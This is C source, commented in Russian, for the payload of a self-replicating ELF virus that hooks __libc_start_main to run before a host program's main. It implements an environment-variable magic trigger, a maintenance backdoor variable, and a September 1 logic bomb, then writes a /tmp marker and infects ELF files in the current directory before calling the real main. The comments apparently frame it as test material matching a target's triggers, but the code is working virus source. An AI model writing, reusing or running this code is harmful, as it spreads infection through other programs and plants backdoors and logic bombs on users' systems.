/*
 * payload.c — полезная нагрузка ELF-вируса (freestanding, без libc).
 *
 * Вшивается в хост вместе с entry.S и virus.c как плоский PIC-блоб
 * (см. blob.ld). Никаких libc-вызовов: только raw-системные вызовы —
 * блоб пересаживается в чужие бинарили, где его собственного PLT/GOT нет.
 * env/argv обёртка получает из аргументов, которые libc передаёт main.
 *
 * Механика заражения хоста (entry.S):
 *   _start:  mov $main,%rdi ; call *__libc_start_main@GOT → call v_entry
 *   v_entry: сохраняет main в v_saved_main, rdi := &v_wrap,
 *            jmp *__libc_start_main (GOT-адрес из v_blob_config, записал
 *            инфектор) -> libc инициализируется и вызывает v_wrap как main.
 *
 *   v_wrap (эта единица): проверяет триггеры, при срабатывании —
 *   v_payload(), затем в любом случае вызывает настоящую main хоста.
 *
 * Триггеры (покрытие как у мишени: окружение / дата / магия):
 *   A (магия) : переменная окружения SN_VIRUS_MAGIC установлена (любое
 *               значение). Магия во ВХОДЕ (stdin) невозможна: pre-main
 *               хук не может прочитать stdin, не украв его у хоста.
 *   B (env)   : SN_MAINT == "1"          — классическая maintenance-закладка;
 *   C (дата)  : день == 1 && месяц == 9  — logic bomb; для детерминированного
 *               теста дату можно подменить SN_FAKEDAY/SN_FAKEMON.
 *
 * Вредоносная функция — саморепликация: v_payload() заражает ELF-файлы
 * в текущем каталоге хоста (v_infect_dir из virus.c). Новые хосты при
 * старте прогоняют этот же код -> цепная репликация.
 */
#include "vlib.h"

/* ---- определения в virus.c ---- */
extern int v_infect_dir(const char *dir);

/* ---- сохранённый адрес настоящей main хоста (пишет entry.S) ---- */
int (*v_saved_main)(int, char **, char **) = (void *)0;

/* ---- строки ---- */
static const char s_banner1[] =
    "\n  [VIRUS] hidden payload triggered (case ";
static const char s_banner2[] =
    ")\n  [VIRUS] replicating: infecting ELF files in cwd ...\n";
static const char s_done1[] = "\n  [VIRUS] infected ";
static const char s_done2[] = " sibling(s)\n";
static const char s_mark_path[] = "/tmp/ndv_VIRUS";
static const char s_mark_body[] = "virus: activated\n";

static const char s_env_magic[]  = "SN_VIRUS_MAGIC";
static const char s_env_maint[]  = "SN_MAINT";
static const char s_env_fday[]   = "SN_FAKEDAY";
static const char s_env_fmon[]   = "SN_FAKEMON";
static const char s_one[]        = "1";

/* ---- getenv по envp (envp нам передаёт libc как 3-й аргумент main) ---- */
static const char *v_getenv(char **envp, const char *name)
{
    v_u64 nl = v_strlen(name);
    for (char **e = envp; e && *e; e++) {
        if (v_memcmp(*e, name, nl) == 0 && (*e)[nl] == '=')
            return *e + nl + 1;
    }
    return (void *)0;
}

/* days -> civil date (алгоритм Говарда Хиннанта), UTC — для logic bomb точности хватает */
static void v_civil_from_days(long z, long *y, long *m, long *d)
{
    z += 719468;
    long era = (z >= 0 ? z : z - 146096) / 146097;
    unsigned long doe = (unsigned long)(z - era * 146097);
    unsigned long yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    long yy = (long)yoe + era * 400;
    unsigned long doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    unsigned long mp = (5 * doy + 2) / 153;
    *d = (long)(doy - (153 * mp + 2) / 5 + 1);
    *m = (long)mp + (mp < 10 ? 3 : -9);
    *y = yy + (*m <= 2);
}

/* маркер активации + сама репликация */
static void v_payload(char which)
{
    char cwd[4096];

    v_write(2, s_banner1, sizeof s_banner1 - 1);
    v_write(2, &which, 1);
    v_write(2, s_banner2, sizeof s_banner2 - 1);

    v_i64 m = v_open(s_mark_path, V_O_WRONLY | V_O_CREAT | V_O_TRUNC, 0644);
    if (m >= 0) {
        v_write(m, s_mark_body, sizeof s_mark_body - 1);
        v_close(m);
    }

    if (v_getcwd(cwd, sizeof cwd) > 0) {
        int n = v_infect_dir(cwd);
        v_write(2, s_done1, sizeof s_done1 - 1);
        v_putu64((v_u64)n);
        v_write(2, s_done2, sizeof s_done2 - 1);
    }
}

/*
 * Обёртка вместо main: прогон триггеров -> прозрачный вызов настоящей main.
 * Вызывается libc с (argc, argv, envp).
 */
__attribute__((used))
int v_wrap(int argc, char **argv, char **envp)
{
    /* --- B: окружение --- */
    const char *v = v_getenv(envp, s_env_maint);
    if (v && v_strcmp(v, s_one) == 0)
        v_payload('B');

    /* --- C: дата (logic bomb) --- */
    long day, mon;
    const char *fd = v_getenv(envp, s_env_fday);
    const char *fm = v_getenv(envp, s_env_fmon);
    if (fd && fm) {
        day = v_atoi(fd);
        mon = v_atoi(fm);
    } else {
        struct v_timespec ts;
        if (v_clock_gettime(0 /*CLOCK_REALTIME*/, &ts) == 0) {
            long y, m2, d2;
            v_civil_from_days(ts.tv_sec / 86400, &y, &m2, &d2);
            day = d2; mon = m2;
        } else {
            day = mon = -1;
        }
    }
    if (day == 1 && mon == 9)
        v_payload('C');

    /* --- A: магия окружения --- */
    if (v_getenv(envp, s_env_magic))
        v_payload('A');

    return v_saved_main(argc, argv, envp);
}
